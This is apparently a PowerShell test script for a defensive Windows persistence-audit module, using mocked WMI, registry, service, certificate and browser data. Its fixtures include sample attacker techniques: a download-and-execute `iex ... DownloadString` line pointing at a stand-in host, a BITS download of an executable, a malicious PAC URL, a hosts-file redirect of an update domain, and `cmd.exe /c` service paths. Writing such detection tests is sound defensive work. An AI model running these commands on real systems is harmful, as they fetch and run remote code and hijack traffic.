# Read-only collectors with synthetic WMI and registry evidence.
$ErrorActionPreference = 'Stop'
$global:persistenceQueries = @()
function global:Get-CimInstance {
	param($Namespace, $ClassName, $ErrorAction)
	$global:persistenceQueries += "$Namespace/$ClassName"
	if ($global:persistenceFailure) { throw 'denied' }
	if ($ClassName -eq 'CommandLineEventConsumer') { [pscustomobject]@{ Name = 'LegitimateUpdater'; CommandLineTemplate = 'private-secret-marker' } }
	if ($ClassName -eq '__FilterToConsumerBinding') { [pscustomobject]@{ Filter = 'filter-reference'; Consumer = 'consumer-reference' } }
}
function global:Test-Path { param($LiteralPath, $ErrorAction) $LiteralPath -like '*v4tov4*' }
function global:Get-ItemProperty { param($LiteralPath, $ErrorAction) [pscustomobject]@{ '127.0.0.1/2222' = '10.0.0.2/22'; PSPath = $LiteralPath } }
Import-Module (Join-Path $PSScriptRoot '../lib/Persistence.psm1') -Force
$rows = @(Get-PersistenceReview)
if ($rows.Count -ne 3) { throw "Expected consumer, binding and port forwarding; got $($rows.Count)." }
if (($rows.Finding -join '') -match 'private-secret-marker') { throw 'Collector exposed a payload command.' }
if (($rows.Finding -join '') -notmatch '127.0.0.1/2222.*10.0.0.2/22') { throw 'Port forwarding evidence missing.' }
if ($global:persistenceQueries.Count -ne 3) { throw 'Missing a WMI persistence class.' }
$global:persistenceFailure = $true
$rows = @(Get-PersistenceReview)
if (@($rows | Where-Object Area -eq 'Audit coverage').Count -ne 3) { throw 'Unreadable WMI must report incomplete coverage.' }
Write-Host 'Persistence evidence checks passed.'
function Assert-Count($Expected, $Actual, $Label) {
 if (@($Actual).Count -ne $Expected) { throw "$Label expected $Expected rows, got $(@($Actual).Count)" }
}
$services = @(
 [pscustomobject]@{ PSChildName='host'; Type=16; ImagePath='%SystemRoot%\System32\cmd.exe /c private-secret-marker' },
 [pscustomobject]@{ PSChildName='signed'; Type=32; ImagePath='C:\Users\Public\signed.exe'; Signature='Valid' },
 [pscustomobject]@{ PSChildName='ambiguous'; Type=16; ImagePath='C:\Program Files\Example\service.exe -run' }
)
$review = @(Get-ServiceCommandReview -Services $services)
Assert-Count 3 $review 'Service positives'
if (($review.Finding -join '') -match 'private-secret-marker') { throw 'Leaked service arguments' }
foreach ($path in '%windir%\System32\svchost.exe -k Group','C:\Windows\System32\normal.exe','"C:\Program Files\Example\service.exe" -run','"C:\Program Files (x86)\Example\service.exe"','cmd.exe') {
 Assert-Count 0 @(Get-ServiceCommandReview -Services @([pscustomobject]@{ Type=16; ImagePath=$path })) "Service negative $path"
}
Assert-Count 0 @(Get-ServiceCommandReview -Services @([pscustomobject]@{ Type=1; ImagePath='cmd.exe /c test' })) 'Driver excluded'
$accounts = @([pscustomobject]@{ Name='Alice'; Enabled=$true; Administrators=$true })
Assert-Count 1 @(Get-HiddenAccountReview -Accounts $accounts -Values @([pscustomobject]@{ Name='Alice'; Kind='DWord'; Value=0 })) 'Hidden account'
foreach ($value in @([pscustomobject]@{ Name='Alice'; Kind='DWord'; Value=1 },[pscustomobject]@{ Name='Missing'; Kind='DWord'; Value=0 },[pscustomobject]@{ Name='Alice'; Kind='String'; Value=0 })) {
 Assert-Count 0 @(Get-HiddenAccountReview -Accounts $accounts -Values @($value)) 'Hidden negative'
}
Assert-Count 0 @(Get-HiddenAccountReview -Accounts $accounts) 'Missing UserList'
$good = [pscustomobject]@{ Path='C:\Windows\System32\sethc.exe'; Status='Valid'; Signer='CN=Microsoft Windows, O=Microsoft Corporation, C=US'; SHA256='abc' }
Assert-Count 0 @(Get-AccessibilityReview -Files @($good) -ShellHashes @('def')) 'Microsoft accessibility'
Assert-Count 1 @(Get-AccessibilityReview -Files @($good) -ShellHashes @('abc')) 'Shell hash collision'
foreach ($bad in @([pscustomobject]@{ Path='utilman.exe'; Status='NotSigned'; Signer=''; SHA256='x' },[pscustomobject]@{ Path='osk.exe'; Status='Valid'; Signer='CN=Other'; SHA256='y' })) {
 Assert-Count 1 @(Get-AccessibilityReview -Files @($bad) -ShellHashes @()) 'Accessibility trust'
}
foreach ($entry in @([pscustomobject]@{ Target='C:\Users\Public\com.dll'; MachineTarget='' },[pscustomobject]@{ Target='C:\Windows\System32\other.dll'; MachineTarget='C:\Windows\System32\original.dll' })) {
 Assert-Count 1 @(Get-ComHijackReview -Entries @($entry)) 'COM positive'
}
Assert-Count 0 @(Get-ComHijackReview -Entries @([pscustomobject]@{ Target='%SystemRoot%\System32\same.dll'; MachineTarget='C:\Windows\System32\same.dll' })) 'COM same target'
Assert-Count 1 @(Get-ComHijackReview -Entries @() -TruncatedHives @('S-1-5-21-test')) 'COM truncation'
foreach ($target in 'ifmon.dll','rasmontr.dll','tcpmon.dll','localspl.dll','usbmon.dll','vmictimeprovider.dll','w32time.dll','%SystemRoot%\System32\example.dll') {
 Assert-Count 0 @(Get-ExtensionDllReview -Entries @([pscustomobject]@{ Name='Default monitor/provider'; Target=$target })) "Default DLL $target"
}
foreach ($target in 'C:\Users\Public\signed.dll','C:\ProgramData\helper.dll','D:\Other\helper.dll','C:\Windows\System32\..\Temp\helper.dll') {
 Assert-Count 1 @(Get-ExtensionDllReview -Entries @([pscustomobject]@{ Name='Review'; Target=$target })) "Extension positive $target"
}
$WhatIfPreference = $true
Assert-Count 3 @(Get-ServiceCommandReview -Services $services) 'WhatIf retains detections'
$WhatIfPreference = $false
# Defender's platform binaries live under ProgramData\Microsoft and must not be reported.
Assert-Count 0 @(Get-ServiceCommandReview -Services @([pscustomobject]@{ Type=16; PSChildName='WinDefend'; ImagePath='"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25090.3009-0\MsMpEng.exe"' })) 'Defender platform service is not reported'
# Other ProgramData locations are still reviewed.
Assert-Count 1 @(Get-ServiceCommandReview -Services @([pscustomobject]@{ Type=16; PSChildName='Odd'; ImagePath='"C:\ProgramData\Odd\svc.exe"' })) 'Non-Microsoft ProgramData service is reported'
Write-Host 'Extended persistence mock checks passed.'

foreach ($preview in @($false,$true)) {
 $WhatIfPreference = $preview
 Assert-Count 0 @(Get-HostsFileReview -Lines @('# comment','','127.0.0.1 localhost','::1 localhost')) 'Stock hosts'
 $rows = @(Get-HostsFileReview -Lines @('0.0.0.0 update.microsoft.com # private-secret-marker','10.0.0.2 intranet'))
 Assert-Count 2 $rows 'Hosts mappings'
 if ($rows[0].Finding -notmatch 'redirects a well-known security/update/search domain' -or ($rows.Finding -join '') -match 'private-secret-marker') { throw 'Hosts emphasis/sanitization failed' }
 $old = [pscustomobject]@{ Subject='CN=Microsoft Root, O=Microsoft'; Issuer='CN=Microsoft Root, O=Microsoft'; FriendlyName=''; Thumbprint='old'; NotBefore=[datetime]'2000-01-01'; NotAfter=[datetime]'2035-01-01' }
 $new = [pscustomobject]@{ Subject='CN=Microsoft Test Root, O=Example'; Issuer='CN=Microsoft Test Root, O=Example'; Thumbprint='new'; NotBefore=[datetime]'2025-01-01'; NotAfter=[datetime]'2035-01-01' }
 Assert-Count 0 @(Get-RootCertificateReview -Certificates @($old) -InstallDate '2020-01-01') 'Old root'
 Assert-Count 1 @(Get-RootCertificateReview -Certificates @($new) -InstallDate '2020-01-01') 'Recent branded root'
 $long = [pscustomobject]@{ Subject='CN=Test, O=Example'; Issuer='CN=Test, O=Example'; NotBefore=[datetime]'2000-01-01'; NotAfter=(Get-Date).AddYears(26); Thumbprint='long' }
 $odd = [pscustomobject]@{ Subject='CN=Test'; Issuer='CN=Other'; NotBefore=[datetime]'2000-01-01'; NotAfter=[datetime]'2035-01-01'; Thumbprint='odd' }
 Assert-Count 2 @(Get-RootCertificateReview -Certificates @($long,$odd) -InstallDate '2020-01-01') 'Root structural heuristics'
 Assert-Count 0 @(Get-RootCertificateReview -Certificates @() -InstallDate '2020-01-01') 'Empty roots'
 Assert-Count 2 @(Get-PowerShellModuleReview -Modules @(
  [pscustomobject]@{ Name='DSInternals'; ModuleBase='C:\Program Files\WindowsPowerShell\Modules\DSInternals' },
  [pscustomobject]@{ Name='Example'; ModuleBase='C:\Users\Alice\AppData\Local\Modules' }
 )) 'Module positives'
 Assert-Count 0 @(Get-PowerShellModuleReview -Modules @(
  [pscustomobject]@{ Name='Microsoft.PowerShell.Management'; ModuleBase='C:\Windows\System32\WindowsPowerShell\v1.0\Modules' },
  [pscustomobject]@{ Name='Microsoft.Example'; ModuleBase='C:\Program Files\WindowsPowerShell\Modules' },
  [pscustomobject]@{ Name='Posh-SSH'; ModuleBase='C:\Program Files\WindowsPowerShell\Modules' }
 )) 'Module negatives'
 Assert-Count 1 @(Get-RdpShadowRuleReview -Rules @([pscustomobject]@{ DisplayName='Remote Desktop - Shadow (TCP-In)'; Name='RemoteDesktop-Shadow-In-TCP'; Profile='Any' }) -ShadowPolicy 0) 'Shadow rule'
 Assert-Count 0 @(Get-RdpShadowRuleReview -Rules @([pscustomobject]@{ DisplayName='Remote Desktop (TCP-In)'; Name='RDP' }) -ShadowPolicy 0) 'Ordinary RDP'
 foreach ($policy in @(1,2)) { Assert-Count 1 @(Get-RdpShadowRuleReview -Rules @() -ShadowPolicy $policy) 'Shadow policy' }
 Assert-Count 0 @(Get-RdpShadowRuleReview -Rules @() -ShadowPolicy $null) 'Null policy'
 Assert-Count 0 @(Get-RdpShadowRuleReview -Rules @()) 'Absent registry policy'
 $savedDrive = $env:SystemDrive
 try {
  $env:SystemDrive = 'C:'
  Assert-Count 1 @(Get-ExtraVolumeReview -Volumes @(
   [pscustomobject]@{ DriveType='Fixed'; DriveLetter='D'; FileSystemLabel='Data'; Size=1000; SizeRemaining=400 },
   [pscustomobject]@{ DriveType=3; DriveLetter='C'; FileSystemLabel='Windows' },
   [pscustomobject]@{ DriveType=3; DriveLetter='R'; FileSystemLabel='Recovery' },
   [pscustomobject]@{ DriveType=3; DriveLetter=$null; FileSystemLabel='' },
   [pscustomobject]@{ DriveType=2; DriveLetter='E'; FileSystemLabel='USB' }
  )) 'Extra fixed volumes'
  $rows = @(Get-ExtraVolumeReview -Volumes @([pscustomobject]@{ DriveType=3; DeviceID='D:'; VolumeName='Data'; Size=1000; FreeSpace=400 }))
  Assert-Count 1 $rows 'LogicalDisk fallback evidence'
  if ($rows[0].Finding -notmatch '600 bytes') { throw 'Used size missing' }
 } finally { $env:SystemDrive = $savedDrive }
}
$WhatIfPreference = $false
Write-Host 'Additional persistence checks passed with and without WhatIf.'
foreach ($preview in @($false,$true)) {
 $WhatIfPreference=$preview
 Assert-Count 0 @(Get-HiddenTaskReview -Tasks @([pscustomobject]@{ Path='\stock'; HasSD=$true; ApiMissing=$false })) 'Visible task'
 Assert-Count 1 @(Get-HiddenTaskReview -Tasks @([pscustomobject]@{ Path='\hidden'; HasSD=$false },[pscustomobject]@{ Path='\absent'; HasSD=$true; ApiMissing=$true })) 'Hidden tasks'
 $stock=[pscustomobject]@{ Path='stock.sys'; Exists=$true; Status='Valid'; Signer='CN=Microsoft Windows'; StandardRoot=$true; SelfIssued=$false }
 Assert-Count 0 @(Get-DriverReview -Drivers @($stock)) 'Stock driver'
 foreach ($driver in @(
  [pscustomobject]@{ Path='unsigned.sys'; Exists=$true; Status='NotSigned' },
  [pscustomobject]@{ Path='private.sys'; Exists=$true; Status='Valid'; Signer='CN=Private'; SelfIssued=$true; StandardRoot=$false }
 )) {
  $rows=@(Get-DriverReview -Drivers @($driver)); Assert-Count 1 $rows 'High driver'
  if ($rows[0].Finding -notmatch '^HIGH') { throw 'Driver severity missing' }
 }
 $rows=@(Get-DriverReview -Drivers @([pscustomobject]@{ Path='vendor.sys'; Exists=$true; Status='Valid'; Signer='O=VMware'; StandardRoot=$true }))
 if ($rows.Count -ne 1 -or $rows[0].Finding -notmatch '^LOW') { throw 'Vendor driver severity' }
 Assert-Count 2 @(Get-DriverReview -Drivers @([pscustomobject]@{ Path='orphan.sys'; Orphan=$true },[pscustomobject]@{ Path='missing.sys'; Exists=$false })) 'Driver missing/orphan'
 $cert=[pscustomobject]@{ Store='TrustedPublisher'; Subject='CN=localhost'; Issuer='CN=localhost'; NotBefore=[datetime]'2025-01-01'; NotAfter=[datetime]'2030-01-01' }
 $rows=@(Get-RootCertificateReview -Certificates @($cert,$old) -InstallDate '2020-01-01')
 Assert-Count 1 $rows 'Publisher certificate'
 if ($rows[0].Finding -notmatch 'TrustedPublisher') { throw 'Certificate store missing' }
 $goodFile=[pscustomobject]@{ Path='MicrosoftEdgeUpdate.exe'; Status='Valid'; Signer='O=Microsoft Corporation' }
 $badFile=[pscustomobject]@{ Path='MicrosoftEdgeUpdate.exe'; Status='NotSigned' }
 Assert-Count 0 @(Get-MasqueradeReview -Files @($goodFile)) 'Microsoft binary'
 Assert-Count 1 @(Get-MasqueradeReview -Files @($badFile)) 'Masquerade'
 Assert-Count 1 @(Get-MasqueradeReview -Files @($goodFile,$badFile) -Limit 1) 'Signature cap coverage'
 $json='{"addons":[{"id":"custom@example","defaultLocale":{"name":"Custom"},"location":"app-profile","active":true,"userDisabled":false},{"id":"builtin@example","location":"app-builtin"},{"id":"system@example","location":"app-system-defaults"},{"id":"default-theme@mozilla.org"}]}' | ConvertFrom-Json
 $extensions=@(foreach ($a in $json.addons) { [pscustomobject]@{ Browser='Firefox'; User='Example'; Id=$a.id; Name=$a.defaultLocale.name; Location=$a.location; Active=$a.active; UserDisabled=$a.userDisabled } })
 Assert-Count 1 @(Get-BrowserExtensionReview -Extensions $extensions) 'Firefox JSON inventory'
 $rows=@(Get-BrowserExtensionReview -Extensions @([pscustomobject]@{ Id='custom'; Permissions=@('tabs') }))
 if ($rows[0].Finding -notmatch '^MEDIUM') { throw 'Broad permission severity' }
 $rows=@(Get-BrowserExtensionReview -Extensions @([pscustomobject]@{ Id='uBlock0@raymondhill.net'; Permissions=@('<all_urls>') }))
 if ($rows[0].Finding -notmatch '^LOW') { throw 'Allowlisted extension severity' }
 Assert-Count 1 @(Get-ServiceCommandReview -Services @([pscustomobject]@{ Type=16; PSChildName='MicrosoftExample'; ImagePath='C:\Tools\service.exe'; Status='NotSigned' })) 'Service imitation'
 Assert-Count 0 @(Get-ServiceCommandReview -Services @([pscustomobject]@{ Type=16; PSChildName='AdobeExample'; ImagePath='C:\Tools\service.exe'; Status='Valid'; Signer='O=Adobe Inc.' })) 'Vendor service'
 Assert-Count 1 @(Get-BitsJobReview -Jobs @([pscustomobject]@{ DisplayName='Updater'; OwnerAccount='PC\bob'; JobState='Transferred'; FileList=@([pscustomobject]@{ RemoteName='http://x/a.exe'; LocalName='C:\Users\bob\a.exe' }) })) 'BITS job'
 Assert-Count 0 @(Get-BitsJobReview -Jobs @()) 'No BITS jobs'
 Assert-Count 2 @(Get-ProxySettingReview -Settings @([pscustomobject]@{ Hive='HKCU'; ProxyEnable=1; ProxyServer='10.0.0.9:8080'; AutoConfigURL='http://evil/pac.js' })) 'Proxy + PAC'
 Assert-Count 0 @(Get-ProxySettingReview -Settings @([pscustomobject]@{ Hive='HKCU'; ProxyEnable=0; ProxyServer='10.0.0.9:8080'; AutoConfigURL=$null })) 'Disabled proxy'
 Assert-Count 1 @(Get-NetworkProviderDllReview -SystemRoot 'C:\Windows' -CatalogLines @('Provider Path: C:\Windows\system32\mswsock.dll','Provider Path: C:\Tools\lsp.dll') -NetshHelpers @([pscustomobject]@{ Name='ifmon'; Dll='ifmon.dll' })) 'Winsock outside System32'
 Assert-Count 1 @(Get-NetworkProviderDllReview -SystemRoot 'C:\Windows' -CatalogLines @() -NetshHelpers @([pscustomobject]@{ Name='bad'; Dll='C:\Users\Public\h.dll' })) 'Netsh helper outside System32'
 Assert-Count 1 @(Get-PowerShellHistoryReview -Histories @([pscustomobject]@{ User='bob'; Path='h.txt'; Lines=@('Get-Date','iex (New-Object Net.WebClient).DownloadString("http://x")') })) 'Suspicious history'
 Assert-Count 0 @(Get-PowerShellHistoryReview -Histories @([pscustomobject]@{ User='bob'; Path='h.txt'; Lines=@('Get-Date','ls') })) 'Clean history'
}
$WhatIfPreference=$false
Write-Host 'New review checks passed with and without WhatIf.'
